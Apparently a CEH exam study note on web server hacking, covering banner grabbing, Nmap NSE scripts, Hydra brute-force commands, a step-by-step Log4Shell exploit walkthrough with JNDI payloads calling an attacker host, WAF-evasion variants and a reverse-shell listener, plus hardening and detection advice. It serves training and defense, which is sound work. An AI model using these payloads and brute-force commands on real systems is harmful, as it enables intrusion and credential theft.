---
tags:
  - CEH-v13
  - web-server-hacking
  - banner-grabbing
  - netcat
  - telnet
  - nmap-nse
  - hydra
  - dictionary-attack
  - ftp-cracking
  - log4j
  - CVE-2021-44228
  - log4shell
  - JNDI-injection
  - RCE
  - gobuster
  - directory-traversal
  - web-footprinting
  - web-server-attacks
aliases:
  - Web Server Hacking
  - Module 13
  - Log4Shell Exploitation
date: 2026-06-24
---

# Web Server Hacking — Module 13

## Overview

Web servers are dual-component systems: **hardware** (physical server) + **software** (HTTP server, app server, OS). A single misconfiguration can expose the entire web infrastructure to attack.

### Web Server Request–Response Model

```
Client (Browser) ──HTTP Request──► Web Server
Web Server ──HTTP Response──► Client
                ↑
        Fetches from App Server / Data Store
```

### Web Server Attack Objectives

Attackers target web servers to achieve:
- Credential and password theft
- Business data exfiltration
- Website defacement
- Root/admin access to backend systems
- Secondary pivot into internal network

---

## Web Server Attack Categories

| Attack Type | Description |
|---|---|
| **DoS / DDoS** | Overwhelm server resources; flood with requests |
| **DNS Server Hijacking** | Redirect DNS queries to attacker-controlled server |
| **DNS Amplification** | Amplified UDP flood using open resolvers |
| **Directory Traversal** | Navigate outside webroot using `../` sequences |
| **MITM** | Intercept/modify traffic between client and server |
| **HTTP Response Splitting** | Inject CRLF (`\r\n`) to split HTTP responses; enables XSS/cache poisoning |
| **Web Cache Poisoning** | Poison shared caches to serve malicious content to all users |
| **Website Defacement** | Replace legitimate content with attacker content |
| **Web Server Misconfiguration** | Default creds, open directories, verbose error pages |
| **SSH Brute Force** | Dictionary/brute force against SSH admin access |
| **Password Cracking** | Dictionary, brute force, hybrid, rainbow table attacks |
| **Phishing** | Fake login pages to harvest credentials |
| **Sniffing** | Passive capture on cleartext protocols (HTTP, FTP, Telnet) |

---

## Phase 1: Web Server Footprinting

### Banner Grabbing

**Banner grabbing** extracts server identification data from HTTP response headers. Reveals: web server type, version, OS hints, technology stack.

#### Netcat Banner Grabbing

**Netcat** (`nc`) reads/writes raw data over TCP — ideal for manual HTTP probing.

```bash
nc -vv www.target.com 80
```

After connecting, send a manual HTTP request:

```
GET / HTTP/1.0
Host: www.target.com

```
*(Press Enter twice after the Host line)*

**Expected output fields:**
- `Server:` — web server type and version (e.g., `Apache/2.4.41`)
- `Content-Type:`
- `Last-Modified:`
- `Accept-Ranges:`
- `ETag:` — entity tag, can reveal file system info

> [!tip] Netcat Flags
> `-v` = verbose; `-vv` = very verbose (connection diagnostics). No `-e` on most modern systems (removed for security).

#### Telnet Banner Grabbing

**Telnet** is a plain-text client-server protocol — no encryption, no authentication. Exploited for banner grabbing by manually sending HTTP requests.

```bash
telnet www.target.com 80
```

After connecting:

```
GET / HTTP/1.0
Host: www.target.com

```

**Output:** Same response headers as Netcat — server type, version, ETag, etc.

> [!warning] Detection Risk
> Both Netcat and Telnet banner grabs appear in web server logs as raw TCP connections or malformed GET requests. Use with caution in real engagements.

> [!important] Exam Tip
> CEH distinguishes Netcat (TCP/UDP swiss army knife) from Telnet (legacy remote access protocol). Both can do banner grabbing but Telnet is older and noisier. Netcat is preferred for flexibility.

#### Comparison: Netcat vs Telnet for Banner Grabbing

| Feature | Netcat | Telnet |
|---|---|---|
| Protocol support | TCP + UDP | TCP only |
| Encryption | None | None |
| Raw mode | Yes | Limited |
| Use in pentesting | Widely used | Legacy use |
| Exam relevance | High | Medium |

---

### Other Web Server Footprinting Tools

These tools are referenced in CEH and should be known conceptually:

| Tool | Primary Function |
|---|---|
| **Netcraft** | Reports web server type, OS, hosting history, uptime; online service at netcraft.com |
| **ID Serve** | Server identification via HTTP headers; detects server software |
| **httprecon** | Advanced HTTP fingerprinting; sends multiple request variants and compares responses |
| **Whatweb** | CLI-based; identifies CMS, server, JS libraries, etc. |
| **Wappalyzer** | Browser extension; fingerprints tech stack in real time |

> [!note] Content Gap
> CEH exam may ask about Netcraft as a passive footprinting tool (no direct connection to target) — Netcraft queries its own historical scan database, so it's considered **passive reconnaissance**.

---

## Phase 2: Web Server Enumeration with Nmap NSE

**Nmap Scripting Engine (NSE)** extends Nmap with Lua scripts for service-specific enumeration.

### Directory and Application Enumeration

```bash
nmap -sV --script=http-enum [target]
```

- Enumerates directories, files, and web application paths on the target
- Compares against a built-in wordlist of common paths (WordPress, PrestaShop, admin panels, etc.)
- Flags exposed directories that should be deleted post-deployment

### Hostname Discovery (DNS BFK Mapper)

```bash
nmap --script hostmap-bfk --script-args hostmap-bfk.prefix=hostmap- www.target.com
```

- Discovers all hostnames that resolve to the target domain
- Reveals virtual host configurations, subdomains

### HTTP TRACE Detection

```bash
nmap --script http-trace -d www.target.com
```

- **HTTP TRACE** method echoes the incoming request back to the client
- Exploitable via **Cross-Site Tracing (XST)** — used to steal cookies even with `HttpOnly` flag
- If TRACE is enabled → server is vulnerable to XST attacks
- Secure servers should return `405 Method Not Allowed` for TRACE

> [!important] Exam Tip
> HTTP TRACE → Cross-Site Tracing (XST). Even if `HttpOnly` is set on a cookie, TRACE can bypass it. Servers should **disable** the TRACE method.

### WAF Detection

```bash
nmap -p80 --script http-waf-detect www.target.com
```

- Probes target with malicious payloads
- Detects changes in response codes indicating filtering by **WAF**, **IDS**, or **IPS**
- A `403 Forbidden` or modified response on payload injection = WAF present

### Summary: Nmap NSE Web Server Scripts

| NSE Script | Command | Purpose |
|---|---|---|
| `http-enum` | `nmap -sV --script=http-enum [target]` | Enumerate directories/apps |
| `hostmap-bfk` | `nmap --script hostmap-bfk ...` | Discover all hostnames for target |
| `http-trace` | `nmap --script http-trace -d [target]` | Detect HTTP TRACE / XST vulnerability |
| `http-waf-detect` | `nmap -p80 --script http-waf-detect [target]` | Detect WAF/IDS/IPS presence |
| `http-methods` | `nmap --script http-methods [target]` | List all allowed HTTP methods |

---

## Phase 3: Password Attacks

### Dictionary Attack Theory

**Dictionary attack** = test credentials against a target using a pre-built wordlist of likely passwords. More targeted than brute force; relies on common password patterns.

Attack taxonomy (know these for CEH MCQs):

| Attack Type | Description |
|---|---|
| **Dictionary** | Wordlist of common/likely passwords |
| **Brute Force** | Exhaustive character space enumeration |
| **Hybrid** | Dictionary + character mutations (add `123`, `!`, etc.) |
| **Rule-based** | Apply transformation rules to base words |
| **Rainbow Table** | Precomputed hash-to-password lookup table |
| **Pre-computed Hashes** | Offline hash cracking using stored hash databases |
| **Distributed Network** | Distributed cracking across multiple machines |

### THC Hydra — FTP Dictionary Attack

**Hydra** is a parallelized network login cracker supporting 50+ protocols (FTP, SSH, HTTP, SMB, RDP, etc.).

#### Step 1: Verify FTP Port is Open

```bash
nmap -p 21 [target IP]
```

#### Step 2: Confirm FTP Service Running

```bash
ftp [target IP]
```

- If prompted for credentials → FTP server is active

#### Step 3: Execute Dictionary Attack

```bash
hydra -L /path/to/Usernames.txt -P /path/to/Passwords.txt ftp://[target IP]
```

**Hydra Flag Reference:**

| Flag | Meaning |
|---|---|
| `-L` | Username **list** (file path) |
| `-l` | Single username |
| `-P` | Password **list** (file path) |
| `-p` | Single password |
| `-t` | Number of parallel threads (default 16) |
| `-v` / `-V` | Verbose / very verbose (show attempts) |
| `-s` | Specify non-default port |
| `-o` | Output results to file |
| `-f` | Stop after first valid credential |

**Example with threading:**

```bash
hydra -L usernames.txt -P passwords.txt -t 4 ftp://10.10.1.11
```

#### Step 4: Access FTP with Cracked Credentials

```bash
ftp [target IP]
# Enter cracked username and password
```

**Useful FTP Commands Post-Login:**

```bash
mkdir Hacked          # Create remote directory
ls / dir              # List files
get filename          # Download file
put filename          # Upload file
help                  # List all commands
quit                  # Exit FTP session
```

> [!important] Exam Tip
> Hydra uses `-L` (capital) for username list and `-P` (capital) for password list. Lowercase `-l` and `-p` are for single values. This distinction is commonly tested.

---

## Phase 4: Exploitation — Log4Shell (CVE-2021-44228)

### Vulnerability Background

| Attribute | Detail |
|---|---|
| **CVE** | CVE-2021-44228 |
| **Name** | Log4Shell / LogJam |
| **Type** | Remote Code Execution (RCE) — Zero-Day |
| **CVSS Score** | 10.0 Critical |
| **Affected Component** | Apache Log4j 2 (Java logging library) |
| **Affected Versions** | Log4j 2.0-beta9 through 2.14.1 |
| **Patched Version** | Log4j 2.15.0+ (disable JNDI lookups by default) |

### Root Cause — JNDI Lookup Mechanism

**Log4j** is a Java logging framework. It supports **JNDI (Java Naming and Directory Interface)** lookups — allowing log messages to trigger network requests to resolve variables.

When a user-controlled string like `${jndi:ldap://attacker.com/a}` is **logged** by Log4j:

1. Log4j recognizes the `${jndi:...}` pattern and performs the lookup
2. Server makes an **outbound LDAP connection** to attacker-controlled server
3. Attacker's LDAP server returns a **malicious Java class** reference
4. Victim server **downloads and executes** the Java class → **RCE**

```
Attacker injects: ${jndi:ldap://attacker.com:1389/exploit}
                               ↓
Log4j performs JNDI lookup → LDAP connection to attacker
                               ↓
Attacker LDAP returns Java class reference
                               ↓
Victim JVM loads & executes class → Reverse shell
```

### Attack Vectors

Log4j logs **everything** — any user-controlled input that gets logged is injectable:
- HTTP headers (`User-Agent`, `X-Forwarded-For`, `Referer`)
- URL parameters
- **Login form fields** (username/password)
- Search queries
- Any application input that passes through a Java logger

### Exploitation Workflow (Log4j-Shell-PoC)

#### Step 1: Reconnaissance

```bash
nmap -sV -sC [target IP]
```

- `-sV` = version detection
- `-sC` = default NSE scripts
- Goal: identify Java-based web servers (Tomcat, Spring Boot, etc.)

#### Step 2: Verify RCE Exploits

```bash
searchsploit -t Apache RCE
```

- Look for **Java/Log4j 2 - Remote Command Execution** entries

#### Step 3: Configure the PoC Exploit Script

**poc.py** (from `log4j-shell-poc` repository) automates:
- Setting up an **LDAP redirect server**
- Serving a **malicious Java class** payload
- Generating the `${jndi:ldap://...}` injection string

JDK path configuration in `poc.py` (lines 62, 87, 99):

```python
# Replace default jdk path with actual installed path
# Line 62: javac path
# Line 87 & 99: java path
/usr/bin/jdk1.8.0_202/bin/javac
/usr/bin/jdk1.8.0_202/bin/java
```

> [!note] Why JDK 8?
> Log4Shell exploitation requires JDK 8 (specifically pre-8u191 for remote class loading via LDAP). Newer JDK versions disabled remote class loading by default, which is part of why the bug was so widespread — old Java deployments everywhere.

#### Step 4: Start Netcat Listener

```bash
nc -lvp 9001
```

- `-l` = listen mode
- `-v` = verbose
- `-p 9001` = bind to port 9001 (the reverse shell callback port)

#### Step 5: Launch the Exploit

```bash
python3 poc.py --userip [attacker IP] --webport 8000 --lport 9001
```

| Parameter | Purpose |
|---|---|
| `--userip` | Attacker's IP (victim will call back here) |
| `--webport` | Port for serving the malicious Java class (HTTP) |
| `--lport` | Listener port (matches `nc -lvp 9001`) |

This generates a payload string like:
```
${jndi:ldap://10.10.1.13:1389/a}
```

#### Step 6: Inject the Payload

- Submit the generated JNDI payload string into the **username field** of the target login form
- Password field can be any value
- Log4j logs the username → triggers JNDI lookup → executes payload

#### Step 7: Catch the Reverse Shell

In the Netcat listener window:
```bash
# Shell arrives — verify access
pwd
whoami     # Should return: root
```

> [!warning] Detection Risk
> Log4Shell generates outbound LDAP/HTTP traffic from the victim server. Modern WAFs and EDR solutions detect the `${jndi:` pattern in HTTP requests. In real engagements, obfuscation variants are used:
> - `${${::-j}${::-n}${::-d}${::-i}:...}`
> - `${${lower:j}${upper:n}${lower:d}i:...}`
> - `%24%7bjndi%3a...%7d` (URL encoded)

> [!important] Exam Tip
> CEH tests Log4j at the conceptual level: JNDI lookup mechanism, CVE number (CVE-2021-44228), affected component (Log4j 2), attack type (RCE), and injection point (any logged user input). Know the CVE and that it's a zero-day RCE via JNDI/LDAP.

---

## Directory Traversal / Content Discovery

**Gobuster** is a brute-force URI and DNS discovery tool. Faster than Dirb/DirBuster.

```bash
# Directory/file brute force mode
gobuster dir -u https://target.com -w /usr/share/wordlists/dirb/common.txt

# DNS subdomain enumeration
gobuster dns -d target.com -w /usr/share/wordlists/subdomains.txt
```

**Common Gobuster Status Codes:**

| Code | Meaning |
|---|---|
| `200` | Found — accessible |
| `301/302` | Redirect |
| `403` | Forbidden — exists but access denied |
| `404` | Not found |

> [!tip] Directory Traversal vs Path Traversal
> - **Directory traversal** (content discovery) = enumerating paths that exist on the server using wordlists
> - **Path traversal attack** = using `../` sequences to escape webroot and read arbitrary files (e.g., `../../../../etc/passwd`)
> These are different techniques — CEH tests both.

---

## Website Mirroring

**Website mirroring** = downloading the entire site structure for offline analysis.

**HTTrack** — open source website copier:

```bash
httrack https://target.com -O /output/directory
```

Use cases for attackers:
- Offline analysis of site structure
- Identifying hidden directories, commented-out code, hardcoded credentials
- Creating convincing phishing replicas

---

## Defense and Detection

### Web Server Hardening Checklist

- **Disable HTTP TRACE method** (prevents XST attacks)
- **Remove/rename default pages and admin paths** (reduce http-enum footprint)
- **Update web server software** (patch CVEs like Log4Shell)
- **Disable verbose error messages** (suppress Server header, stack traces)
- **Deploy WAF** (detect injection patterns including JNDI payloads)
- **Restrict FTP access** with strong credentials or disable if unused
- **Use SFTP/FTPS** instead of plain FTP (encrypted channel)
- **Enforce password policies** (prevent dictionary/brute force success)

### Detecting Log4Shell in the Wild

- Monitor outbound **LDAP (TCP 389)** and **RMI (TCP 1099)** connections from web servers
- WAF rules: block requests containing `${jndi:` pattern
- SIEM alert: unexpected outbound HTTP(S) from application servers
- Log4j patch: upgrade to 2.15.0+; set `log4j2.formatMsgNoLookups=true` as mitigation

### FTP Brute Force Detection

- Monitor for **multiple failed authentication attempts** on port 21
- Rate-limit FTP login attempts
- Use fail2ban or equivalent to block IPs after N failures
- Prefer **SFTP (port 22)** over FTP — encrypted, uses SSH keys

---

## Exam Cheatsheet

### Banner Grabbing

| Tool | Command | Purpose |
|---|---|---|
| `nc` (Netcat) | `nc -vv target.com 80` | Raw TCP banner grab |
| `telnet` | `telnet target.com 80` | Legacy banner grab |
| Both | `GET / HTTP/1.0` + `Host: target.com` + 2× Enter | HTTP request after connect |

**Grabbed fields:** `Server:`, `Content-Type:`, `Last-Modified:`, `Accept-Ranges:`, `ETag:`

### Nmap NSE Web Scripts

| Script | Command | Purpose |
|---|---|---|
| `http-enum` | `nmap -sV --script=http-enum [target]` | Directory/app enumeration |
| `hostmap-bfk` | `nmap --script hostmap-bfk --script-args hostmap-bfk.prefix=hostmap- [target]` | Hostname discovery |
| `http-trace` | `nmap --script http-trace -d [target]` | Detect HTTP TRACE / XST |
| `http-waf-detect` | `nmap -p80 --script http-waf-detect [target]` | Detect WAF/IDS/IPS |

### THC Hydra

| Flag | Meaning |
|---|---|
| `-L file` | Username list |
| `-l user` | Single username |
| `-P file` | Password list |
| `-p pass` | Single password |
| `-t N` | Threads |
| `-f` | Stop on first valid hit |
| `-v` / `-V` | Verbose / show each attempt |

```bash
# FTP dictionary attack
hydra -L users.txt -P passwords.txt ftp://[target]

# SSH brute force
hydra -L users.txt -P passwords.txt ssh://[target]

# HTTP POST form
hydra -L users.txt -P passwords.txt [target] http-post-form "/login.php:user=^USER^&pass=^PASS^:Invalid"
```

### Log4Shell (CVE-2021-44228)

| Attribute | Value |
|---|---|
| CVE | CVE-2021-44228 |
| Aliases | Log4Shell, LogJam |
| Type | RCE (Remote Code Execution) — Zero-Day |
| CVSS | 10.0 Critical |
| Affected | Apache Log4j 2 (v2.0-beta9 to v2.14.1) |
| Mechanism | JNDI lookup → LDAP → malicious Java class → RCE |
| Injection point | Any user input that gets logged (username, headers, params) |
| Payload format | `${jndi:ldap://attacker:1389/exploit}` |
| Patch | Log4j 2.15.0+; `log4j2.formatMsgNoLookups=true` |

```bash
# Recon
nmap -sV -sC [target]
searchsploit -t Apache RCE

# Listener
nc -lvp 9001

# Launch exploit
python3 poc.py --userip [attacker] --webport 8000 --lport 9001
```

### Directory Discovery

```bash
# Gobuster directory brute force
gobuster dir -u https://target.com -w /usr/share/wordlists/dirb/common.txt

# Nmap NSE (same purpose)
nmap -sV --script=http-enum [target]
```

### Key Distinctions for CEH MCQs

| Concept | Detail |
|---|---|
| HTTP TRACE → | Cross-Site Tracing (XST) — bypasses HttpOnly cookie flag |
| Netcat vs Telnet | Netcat = TCP+UDP, flexible; Telnet = TCP only, legacy |
| Banner grabbing reveals | Server type/version, OS hints, ETag (file system info) |
| Hydra `-L` vs `-l` | Capital = file/list; lowercase = single value |
| Log4j attack path | Logged input → JNDI lookup → LDAP → Java class → RCE |
| Dictionary vs Brute force | Dictionary = wordlist; Brute force = exhaustive character space |
| Gobuster 403 | Page exists but access denied (still useful intel) |
| Netcraft | Passive recon — queries its own DB, never touches target directly |
| HTTP response splitting | Inject CRLF `\r\n` into headers to split responses |
| Web cache poisoning | Trick shared cache into serving malicious content to all users |
